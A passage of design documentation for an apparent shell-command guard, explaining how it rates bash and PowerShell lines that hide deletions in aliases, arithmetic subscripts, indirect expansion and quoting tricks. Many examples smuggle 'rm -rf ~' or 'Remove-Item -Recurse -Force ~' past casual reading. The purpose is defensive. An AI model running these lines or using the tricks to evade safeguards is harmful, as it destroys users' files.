Remove-Item -Recurse -Force *` may run the block in the session, which then moves the line home.

### The names come from the whole line

As the names are read from the whole line first, a command written before the name is set is judged by it too.
That matters for one that runs after it: in a function body, a loop or a `trap`.
So `function f { x -Recurse -Force ~
}; Set-Alias x Remove-Item; f` is a `delete`.

A name set by a script the line runs (`Invoke-Expression 'Set-Alias x Remove-Item'`) is read when that script is.
So a command of that name judged before is not judged by it.
It is `unknown`, with the reason `sets an alias or function for a command the line may have
run already`.

The names are one table for the whole line, a child shell's (`pwsh -c "Set-Alias …"`) among them.
But a child cannot change what its parent runs.
So `Get-ChildItem; pwsh -c "Set-Alias Get-ChildItem Get-Date"` is
`unknown` by that reason.
It is rare, and fails closed.

### What cannot be read

These are `unknown`, as what cannot be read:

- an alias to a command only known when it runs.
  Examples are `Set-Alias x $t`, `Set-Item
  Alias:x $t`, `$alias:x = $t`, and a splat that may hold the value.
  A command of the name is `runs an alias the line sets to a command only known when it
  runs`;
- a function whose body is only known when it runs.
  A command of the name is
  `runs a function the line sets to a block only known when it runs`;
- an alias whose name is only known when it runs (`Set-Alias $n Remove-Item`,
  `Set-Alias @p`), or not given at all.
  The reason is `sets an alias whose name is only known when
  it runs`.
  - The commands `Set-Alias`, `New-Alias` and
    `Set-Item` also take the name from the properties of what the pipeline hands them (`$o | Set-Alias`, `$o | Set-Item`).
    That may be any command after it.
  - And `Import-Alias` (also `ipal`) sets every alias in a file the line may have written itself.
    An example is `'x,Remove-Item' | Set-Content a.csv; Import-Alias
    a.csv; x -Recurse -Force ~`.

A name set to something only known when it runs, with no command of that name, is safe.
So `Set-Alias x $t` alone runs nothing.

### Limits

- A line reads at most 64 names.
  The same name set to the same command again counts once.
  Past that it is `unknown` (`sets more aliases and functions than the guard reads`).
- A line adds at most 256 readings in all.
  Past that it is `unreadable` (`runs
  commands through more aliases than the guard reads`).
  Each reading is one more unit to judge, so the work stays bounded however many times a name is used.

What a name stands for is worked out once, with the key of each target taken when it is set.
So a command of a name costs one lookup, however many targets of its own key the name has.

A module's aliases and functions, and the names a profile sets, are not read.
Only what the line itself writes is read.

## Values read again as code

Bash reads some values a second time, and runs the code it finds in them then.
So a variable's value is code where it is read so, not where it is set.

### Arithmetic

**Arithmetic** reads a variable's value as an expression.
A subscript in that expression is expanded, `$(…)` and all.
So `x='a[$(rm -rf ~)]'; echo
$((x))` deletes the home directory.

These places read arithmetic:

- `$((…))` and `$[…]`.
  That holds also in the body of an unquoted here-document, where the grammar reads `$((x))` as a command;
- `((…))`, and the three parts of `for
  ((…))`;
- each word of `let`, also behind `builtin` and `command`, and spelled
  `\let` or `'let'`;
- both sides of `-eq`, `-ne`, `-lt`, `-le`, `-gt` and
  `-ge` in `[[ … ]]`.
  Not in `[ … ]` and `test`, which read numbers only;
- an array's subscript: `${a[i]}`, `a[i]=1`, and the key of each `[k]=v` of an indexed array, `a=([k]=v)`.
  An array declared with `-A` has text keys;
- the offset and length of `${x:i:j}`, `${@:i:j}` and `${1:i}`;
- every value given to a variable the line gives the integer attribute.
  The attribute comes from `declare -i n`, also `local -i`, `typeset -i`, and a `declare` behind `builtin` or
  `command`.
  The value may come from an assignment, `read`, `printf -v`, `${n:=…}` and the words of
  `for n in …` alike.

A name in an expression reads its value.
So does `$x` in one.
And `$1` reads the first positional parameter, and `$@` and `$*` read them all.
A name that is assigned (`(( x = 1 ))`, `let x=1`) is not read, but
`x += 1` is.
And `${#x}` is a length that reads no value as code.

### Other places that read a value again

- **A subscript in a variable's name** that a builtin reads is arithmetic too.
  Examples are `unset 'a[i]'`, `read 'a[i]'`, `printf -v 'a[i]'`, `getopts o 'a[i]'`,
  `declare 'a[i]=1'`, `[[ -v a[i] ]]` and `test -v 'a[i]'`.
- **`${!x}`** reads the variable the value of `x` names, and its subscript as arithmetic.
  So `x='a[$(rm -rf ~)]'; echo ${!x}` deletes, and so does
  `x='a[i]'; i='a[$(rm -rf ~)]'; echo ${!x}`.
  - In arithmetic, `${!x}` reads the value of each variable the values of `x` name as an expression.
    An example is `x=y;
    y='a[$(rm -rf ~)]'; echo $(( ${!x} ))`.
  - The forms `${!x@}`, `${!x*}` and `${!a[@]}` list names and keys, and read no value.
  - A reference (`declare -n r=…`, also
    `local -n` and `typeset -n`, not `export -n`) is read the same way, where it is declared.
    So `declare -n r='a[$(rm -rf ~)]'; echo $r` deletes.
- **`${x@P}`** expands the value as a prompt.
  Its escapes are decoded as a
  `PS4`'s are (see [Actions that run later](#actions-that-run-later)).
  Then its `$(…)` and backticks run.
  The form `${!y@P}` does the same to each variable the values of `y` name.
  The forms `${x@Q}`, `${x@U}` and the other operators run nothing.

### The values the line gives

The values are the ones the line gives, wherever it gives them, and whether or not that runs before the read:

- an assignment, also after `export`,
  `declare`, `local` and the like, quoted or not, an element of an array, and
  `+=`;
- each word of a `for` loop;
- `${x:=v}`;
- the positional parameters, from `$1` on.
  They are given by `set -- …` (or `set` with words after its options), and by a call of a function the line defines.

A value written in text is read as the code it holds where the read is: `$(…)`, backticks and `${…}`.
A `${…}` may itself read another value again.
It is read as a nested script whose findings are the line's.
So the lines above are the `delete` of `~`.

A value is followed through the names it holds.
So `x='a[$(rm -rf ~)]'; y=x; echo
$((y))` deletes too.

### Values that read as safe

A value that names no code reads as safe.
Examples are `x=3; echo
$((x + 1))`, `i=0; echo ${a[i]}`, and `n=$((n + 1))` (an arithmetic expansion is a number).
So is `for i in 1 2 3; do echo $((i * 2)); done`.

So does a value that is always a number:

- `$?`, `$#`, `$$` and `$!`;
- a length (`${#x}`,
  `${#a[@]}`);
- a range of numbers (`for i in {1..5}`);
- the counters bash fills: `$RANDOM`, `$SRANDOM`, `$SECONDS`, `$EPOCHSECONDS`, `$LINENO`,
  `$BASHPID`, `$PPID`, `$UID` and `$EUID`.

A counter counts only as long as the line names it nowhere but where it reads it.
The guard looks for it in the line once for each counter, however many assignments read it.
A lookup for each assignment would read a line of `D=/x/$RANDOM; ` repeated in time that grows with the square of the line.
A counter the line unsets or declares is a variable like any other.
So `cargo build; rc=$?; [[ $rc -eq 0 ]]`,
`n=${#arr[@]}; echo $((n-1))` and `x=$RANDOM` stay safe.

### Values only known when they run

A value only known when it runs is `unknown`, at each place that reads it so.
The reason is `may run code a
variable holds that is only known when it runs`.
These are such values:

- one set from a substitution or another variable (`x=$(cat f)`, `x="$y"`);
- one set by `read`, `mapfile`, `printf -v` or `getopts`;
- one set by a `for` over words that expand or match names (`for x in *`, `for x in $(seq 5)`, `for x; do`);
- one set by
  `${x:=…}` with a quote or an expansion in its word;
- pieces joined by `+=` when any of them holds a `$` or a backtick.
  So `x='$'; x+='(rm -rf ~)'` is
  `$(rm -rf ~)`;
- a word with a backslash before a `$` or a backtick outside quotes (`x=a[\$\(rm\ -rf\ ~\)]`), which the grammar may read apart;
- every positional parameter, once the line shifts them.

So is any of these:

- a variable given more than 16 distinct values;
- a value that names more than 256 variables;
- a read that follows more than 64 names.

A variable the line does not set at all is the environment the caller runs the line in.
It is not judged.
So `echo $((COLUMNS - 1))` and `echo $(($1))` stay safe.

### A command's output read as arithmetic

The output of a command that arithmetic reads is an expression too.
So
`$(( $(echo 'a[$(rm -rf ~)]') ))` runs the code the command prints.
The guard cannot know what a program prints.
So arithmetic that reads a substitution is `unknown`, wherever it is.
The reason is `may run code in a command's
output that arithmetic reads`.
Examples are `$(( $(cat f) ))`, `[[ $(id -u)
-eq 0 ]]` and `${a[$(cmd)]}`.

This is the price of the rule: some ordinary lines become `unknown`, where the programs only print numbers.
Examples are `start=$(date +%s); make; echo $((
$(date +%s) - start ))` and `[[ $(wc -l < f) -gt 0 ]]`.
But `[ "$(id -u)" -eq 0 ]` reads numbers only, and stays safe.

### How the values are read

The tree is read for the values once, before the walk.
The walk reads them again where each read is.
That work is kept out of the frame of the walk itself, which recurses once for each level of the parse tree.
So a line nested to the limit still fits a thread's stack.
See [What cannot be read is risky](unknown-values.md#what-cannot-be-read-is-risky).

### Quoted text read as the shell reads it

Quoted text the grammar keeps as text is read as the shell reads it in two more places:

- **Single quotes in a `${…}` word inside double quotes** are text, so what they hold is expanded.
  The same goes for the body of a here-document with an unquoted delimiter, which the shell reads the same way.
  - So `echo "${x:-'$(rm -rf ~)'}"`
    and `echo "${x/y/'$(rm -rf ~)'}"` delete.
  - So do a word with text around the quotes (`"${x:-a'$(rm -rf ~)'b}"`), an ANSI-C string (`"${x:-$'…'}"`), and a nested `${…}`.
  - Outside double quotes they quote.
    So `echo ${x:-'$(rm -rf
    ~)'}` stays safe, as do `echo "${x:-default}"` and `echo "${x:-'a b'}"`.
  - A backslash still escapes there.
    So ``echo "${x:-'\`'}"`` holds a plain backtick and stays safe.
- **A backslash inside backticks** before a backtick, a `$` or a backslash goes before the code is read.
  So an escaped backtick starts a substitution of its own: ```echo "`echo \`rm -rf ~\``"``` deletes.
  The code is read as the here-document's backticks are (`\"` both ways, bash's and dash's).
